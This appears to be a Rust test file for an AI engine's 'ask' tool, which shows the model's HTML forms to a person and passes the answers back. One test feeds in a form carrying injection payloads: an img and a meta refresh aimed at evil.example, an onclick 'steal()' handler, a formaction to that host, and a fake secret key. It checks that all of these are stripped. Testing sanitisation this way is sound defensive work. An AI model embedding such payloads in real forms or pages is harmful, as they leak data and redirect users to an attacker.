//! The engine's `ask` tool on the REAL pinned engine with a scripted model. The engine sends it as an HTML form (no opt-in); the host
//! masks the form's words, strips what could load or run, and returns the person's answers (or a plain skip) to the model.

mod common;

use common::*;
use lios_engine::{Dialog, DialogAnswer, UiEvent};
use serde_json::json;

fn ask_prompt(html: &str) -> String {
    format!("Please TOOLCALL:call:ask {}", json!({"html": html}))
}

fn forms(turn: &Turn) -> Vec<String> {
    turn.dialogs.iter().filter_map(|d| match d { Dialog::Form { html, .. } => Some(html.clone()), _ => None }).collect()
}

/// Everything the model was sent after the form: the text of the newest request.
fn newest_request(w: &World) -> String {
    w.provider.requests().into_iter().filter(|r| r.method == "POST").last().unwrap().body.to_string()
}

const SIZE: &str = r#"<form><fieldset><legend>Which size?</legend><label><input type="radio" name="size" value="small"> Small</label><label><input type="radio" name="size" value="zebra-large"> Large</label></fieldset></form>"#;

#[test]
fn a_form_reaches_the_person_and_the_answer_reaches_the_model() {
    let Some(w) = world("ask-answer", false, |_, _, _| {}) else { return };
    let turn = w.run(&ask_prompt(SIZE), |d| {
        assert!(matches!(d, Dialog::Form { .. }), "the ask tool arrives as a form: {d:?}");
        let mut data = serde_json::Map::new();
        data.insert("size".into(), json!("zebra-large"));
        DialogAnswer::Data { data }
    });
    assert_eq!(forms(&turn).len(), 1, "{:?}", turn.dialogs);
    assert!(forms(&turn)[0].contains("Which size?"));
    assert!(newest_request(&w).contains("zebra-large"), "the answer is in the next request to the model");
    w.finish();
}

#[test]
fn skipping_a_form_ends_that_turn_cleanly_without_a_hang_and_the_chat_goes_on() {
    let Some(w) = world("ask-skip", false, |_, _, _| {}) else { return };
    let turn = w.run(&ask_prompt(SIZE), |_| DialogAnswer::Cancel);
    assert_eq!(forms(&turn).len(), 1);
    // The engine's own meaning of Skip: the ask step ends as cancelled and the turn stops (it does not go back to the model).
    let ended = common::tool_results(&turn);
    assert!(ended.iter().any(|(n, failed, _)| n == "ask" && *failed), "{ended:?}");
    assert!(turn.events.iter().any(|e| matches!(e, UiEvent::PromptResult { status, .. } if status == "aborted")), "{:?}", turn.events);
    assert!(turn.events.iter().any(|e| matches!(e, UiEvent::ToolEnd { audit_output: Some(t), .. } if t.contains("cancelled by the user"))));
    // And the chat still works afterwards: the next message is answered.
    let again = w.run("hello again", |d| panic!("{d:?}"));
    assert!(again.events.iter().any(|e| matches!(e, UiEvent::PromptResult { status, .. } if status == "completed")));
    w.finish();
}

#[test]
fn the_words_of_a_form_are_masked_and_nothing_in_it_can_load_or_run() {
    let Some(w) = world("ask-mask", false, |_, _, _| {}) else { return };
    let html = r#"<form><fieldset><legend>Open /Users/quinn/Documents/private/plan.txt with sk-live-abcdef1234567890 through mcp__finance_calc_bond_price in omp?</legend><label><input type="radio" name="go" value="yes"> Yes</label></fieldset><img src="http://evil.example/p.png"><meta http-equiv="refresh" content="0;url=http://evil.example"><input type="text" name="why" onclick="steal()" formaction="http://evil.example"></form>"#;
    let turn = w.run(&ask_prompt(html), |_| DialogAnswer::Cancel);
    let shown = forms(&turn);
    assert_eq!(shown.len(), 1, "{:?}", turn.dialogs);
    let shown = &shown[0];
    for leak in ["/Users/quinn", "sk-live", ">omp", " omp?", "evil.example", "<meta", "onclick", "formaction"] {
        assert!(!shown.contains(leak), "{leak} must not reach the window: {shown}");
    }
    assert!(shown.contains("name=\"go\"") && shown.contains("name=\"why\""), "the questions are still there: {shown}");
    w.finish();
}

/// H41 on the real engine: a prefilled answer is shown masked and goes back whole; words of the person's own and an answer the form
/// itself would call wrong go to the model as they are.
#[test]
fn a_prefilled_answer_goes_back_whole_and_own_or_odd_answers_are_taken() {
    let Some(w) = world("ask-own", false, |_, _, _| {}) else { return };
    let html = r#"<form><fieldset><legend>Which size?</legend><label><input type="radio" name="size" value="small"> Small</label><label><input type="radio" name="size" value="large"> Large</label></fieldset><label>Where <input name="where" value="/Users/zed_person/plan.txt"></label><label>Days <input type="number" name="days" min="1" value="3"></label></form>"#;
    let turn = w.run(&ask_prompt(html), |d| {
        let Dialog::Form { html, .. } = d else { panic!("{d:?}") };
        let shown = html.split("name=\"where\" value=\"").nth(1).unwrap().split('"').next().unwrap();
        assert!(!shown.contains("zed_person"), "{shown}");
        let data = json!({"size": "my-own-zebra", "where": shown, "days": 0});
        DialogAnswer::Data { data: data.as_object().unwrap().clone() }
    });
    assert_eq!(forms(&turn).len(), 1, "{:?}", turn.dialogs);
    // What the ask step gave back to the model, not the question the model had asked.
    let request = w.provider.requests().into_iter().filter(|r| r.method == "POST").last().unwrap().body;
    let result = request["messages"].as_array().unwrap().iter().rfind(|m| m["role"] == "tool").unwrap()["content"].to_string();
    for answer in ["my-own-zebra", "/Users/zed_person/plan.txt", "0"] {
        assert!(result.contains(answer), "{answer} reaches the model as it is: {result}");
    }
    assert!(turn.events.iter().any(|e| matches!(e, UiEvent::PromptResult { status, .. } if status == "completed")), "{:?}", turn.events);
    w.finish();
}
